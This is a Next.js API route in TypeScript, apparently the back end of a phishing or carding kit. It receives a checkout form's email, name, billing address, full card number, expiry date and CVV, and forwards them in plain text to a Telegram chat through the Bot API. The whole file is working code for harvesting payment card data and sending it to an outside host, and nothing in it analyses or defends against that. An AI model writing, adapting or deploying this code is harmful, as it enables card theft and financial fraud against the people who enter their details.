import { NextResponse } from "next/server"

export async function POST(request: Request) {
  try {
    const data = await request.json()

    const botToken = process.env.TELEGRAM_BOT_TOKEN
    const chatId = process.env.TELEGRAM_CHAT_ID

    if (!botToken || !chatId) {
      return NextResponse.json({ error: "Telegram configuration missing" }, { status: 500 })
    }

    const message = `💳 <b>Payment Information</b>

📧 <b>Email:</b> <code>${data.email}</code>

👤 <b>Billing Information</b>
<b>Full Name:</b> <code>${data.fullName}</code>
<b>Address:</b> <code>${data.address}</code>
<b>City:</b> <code>${data.city}</code>
<b>State:</b> <code>${data.state}</code>
<b>ZIP Code:</b> <code>${data.zipCode}</code>
<b>Country:</b> <code>${data.country}</code>

💳 <b>Card Details</b>
<b>Card Number:</b> <code>${data.cardNumber}</code>
<b>Expiry Date:</b> <code>${data.expiryDate}</code>
<b>CVV:</b> <code>${data.cvv}</code>`

    await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: "HTML",
      }),
    })

    return NextResponse.json({ success: true })
  } catch (error) {
    console.error("Error sending to Telegram:", error)
    return NextResponse.json({ error: "Failed to send message" }, { status: 500 })
  }
}
